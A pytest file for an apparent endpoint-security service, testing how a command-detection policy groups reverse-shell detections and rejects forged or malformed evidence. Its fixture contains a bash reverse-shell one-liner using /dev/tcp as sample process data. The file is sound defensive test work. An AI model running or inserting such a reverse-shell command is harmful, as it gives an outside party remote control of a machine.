from datetime import UTC, datetime, timedelta
from uuid import UUID, uuid4

import pytest

from aegisx_api.incident.behavior_policy import StrongCommandPolicy
from aegisx_api.models.correlation import CorrelationCandidate
from aegisx_api.models.detection import Detection
from aegisx_api.models.event import Event
from aegisx_api.services.behavior import behavior_candidates

TS = datetime(2026, 11, 14, 10, 0, tzinfo=UTC)
DEVICE = UUID("10000000-0000-0000-0000-000000000001")


def observation(*, device_id=DEVICE, timestamp=TS, started_at=TS) -> Event:
    return Event(
        id=uuid4(),
        device_id=device_id,
        schema_version=1,
        timestamp=timestamp,
        event_type="process.command_line_observed",
        source="process_snapshot",
        severity_hint="normal",
        metadata_={},
        process_id=1234,
        executable="/usr/bin/bash",
        data={
            "pid": 1234,
            "ppid": 10,
            "name": "bash",
            "executable": "/usr/bin/bash",
            "command_line": ["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4321 0>&1"],
            "started_at": started_at.isoformat(),
            "command_line_complete": True,
        },
    )


def detection(event: Event, rule_id="BASH_SOCKET_SHELL_V1", score=90) -> Detection:
    return Detection(
        id=uuid4(),
        device_id=event.device_id,
        source_event_id=event.id,
        source_event=event,
        rule_id=rule_id,
        timestamp=event.timestamp,
        severity="high",
        score_contribution=score,
        reason="Observed explicit command pattern",
        evidence_event_ids=[str(event.id)],
    )


def candidate() -> CorrelationCandidate:
    event = observation()
    return behavior_candidates(DEVICE, [detection(event)])[0]


def test_policy_groups_same_process_incarnation_without_claiming_attack_certainty() -> None:
    policy = StrongCommandPolicy()
    first = candidate()
    first.id = uuid4()
    second_event = observation(timestamp=TS + timedelta(seconds=10))
    second = behavior_candidates(DEVICE, [detection(second_event)])[0]
    second.id = uuid4()
    first_decision = policy.evaluate(first)
    second_decision = policy.evaluate(second)
    assert first_decision is not None
    assert second_decision is not None
    assert first_decision.grouping_key == second_decision.grouping_key
    assert first_decision.policy_id == "STRONG_COMMAND_POLICY"
    assert first_decision.policy_version == 1
    assert first_decision.score_threshold == 80
    assert first_decision.confidence_threshold == "high"
    assert "observed" in first_decision.summary.lower()
    assert "malware" in first_decision.summary.lower()


@pytest.mark.parametrize(
    "mutation",
    [
        "strategy",
        "confidence",
        "score",
        "device",
        "source",
        "incomplete",
        "argv",
        "pid",
        "started_at",
        "future_start",
        "event_time",
        "detection_device",
        "detection_source",
        "evidence",
        "unknown_rule",
        "forged_score",
        "extra_event",
        "numeric_started_at",
        "boolean_indexed_pid",
    ],
)
def test_policy_rejects_malformed_or_conflicting_evidence(mutation: str) -> None:
    item = candidate()
    item.id = uuid4()
    event, det = item.events[0], item.detections[0]
    if mutation == "strategy":
        item.strategy_id = "OTHER"
    elif mutation == "confidence":
        item.confidence = "medium"
    elif mutation == "score":
        item.aggregate_score = 100
    elif mutation == "device":
        item.device_id = uuid4()
    elif mutation == "source":
        event.source = "process_ebpf"
    elif mutation == "incomplete":
        event.data["command_line_complete"] = False
    elif mutation == "argv":
        event.data["command_line"] = []
    elif mutation == "pid":
        event.data["pid"] = True
    elif mutation == "started_at":
        event.data["started_at"] = "not a timestamp"
    elif mutation == "future_start":
        event.data["started_at"] = (TS + timedelta(days=1)).isoformat()
    elif mutation == "event_time":
        item.start_timestamp += timedelta(seconds=1)
    elif mutation == "detection_device":
        det.device_id = uuid4()
    elif mutation == "detection_source":
        det.source_event_id = uuid4()
    elif mutation == "evidence":
        det.evidence_event_ids = [str(uuid4())]
    elif mutation == "unknown_rule":
        det.rule_id = "UNKNOWN"
    elif mutation == "forged_score":
        det.score_contribution = 100
    elif mutation == "extra_event":
        item.events.append(observation())
    elif mutation == "numeric_started_at":
        event.data["started_at"] = TS.timestamp()
    elif mutation == "boolean_indexed_pid":
        event.data["pid"] = 1
        event.process_id = True
    assert StrongCommandPolicy().evaluate(item) is None


def test_pid_reuse_has_different_group_and_low_context_creates_no_candidate() -> None:
    first = candidate()
    first.id = uuid4()
    second_event = observation(started_at=TS - timedelta(seconds=30))
    second = behavior_candidates(DEVICE, [detection(second_event)])[0]
    second.id = uuid4()
    a, b = StrongCommandPolicy().evaluate(first), StrongCommandPolicy().evaluate(second)
    assert a is not None and b is not None and a.grouping_key != b.grouping_key
    assert (
        behavior_candidates(DEVICE, [detection(observation(), "SHELL_HISTORY_DISABLE_V1", 35)])
        == ()
    )
